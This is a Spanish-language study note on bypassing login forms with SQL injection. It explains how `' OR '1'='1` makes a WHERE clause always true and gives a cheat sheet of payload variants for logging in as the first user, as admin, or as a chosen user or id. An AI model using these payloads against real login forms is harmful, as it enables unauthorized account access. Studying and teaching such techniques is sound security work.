---
tags:
  - webapp
  - sqli
  - authbypass
---
## Conceptos Clave (TL;DR)

* "Subvertir la lógica de la consulta" consiste en manipular la condición `WHERE` para que siempre evalúe verdadero y así omitir la autenticación.
* El payload clásico es `' OR '1'='1`, que cierra la cadena del usuario y añade una condición universalmente verdadera unida por `OR`.
* Por la precedencia de operadores, un `OR` verdadero hace que toda la cláusula `WHERE` devuelva filas aunque las demás condiciones (usuario/contraseña) fallen.
* Permite iniciar sesión sin credenciales válidas, normalmente como el primer usuario de la tabla (a menudo el administrador).

## Herramientas Clave

* **Navegador / Burp Repeater**: Para enviar el payload en el formulario de login.

## Metodología Paso a Paso

### Fase 1: Analizar la consulta esperada
La consulta de login típica es `... WHERE username='user' AND password='pass'`. El objetivo es que devuelva al menos una fila.

### Fase 2: Inyectar la condición verdadera
Introducir `admin' OR '1'='1` en el campo usuario. La consulta se transforma en `... WHERE username='admin' OR '1'='1' AND password='...'`.

### Fase 3: Ajustar comillas y cierre
Equilibrar las comillas para no romper la sintaxis. Si queda una comilla sobrante, cerrar la condición con otra inyección o comentar el resto.

## Cheat Sheet de Comandos

```sql
-- CONSULTA ORIGINAL
SELECT * FROM logins WHERE username='[user]' AND password='[pass]';

-- PAYLOAD EN EL CAMPO USERNAME
admin' OR '1'='1
-- Resultado: WHERE username='admin' OR '1'='1' AND password='...'
--   AND se evalúa primero: (username='admin') OR ('1'='1' AND password='...') => TRUE

-- VARIANTES ÚTILES
' OR 1=1 -- -           -- comenta el resto de la consulta
' OR '1'='1' -- -
tom' OR '1'='1          -- loguea como tom si existe
' OR id=1 -- -          -- fuerza un usuario concreto por id
```

## "Gotchas" y Troubleshooting

* **Login como primer usuario**: Con `OR '1'='1'` la consulta devuelve TODAS las filas; la app suele autenticar con la primera, normalmente `admin` (id=1).
* **Elegir usuario**: Para loguear como alguien concreto usa `username='target' OR ...` o filtra por id.
* **Equilibrio de comillas**: Si el payload deja comillas desbalanceadas, preferir cerrar con un comentario `-- -` (espacio tras los guiones es obligatorio en MySQL).
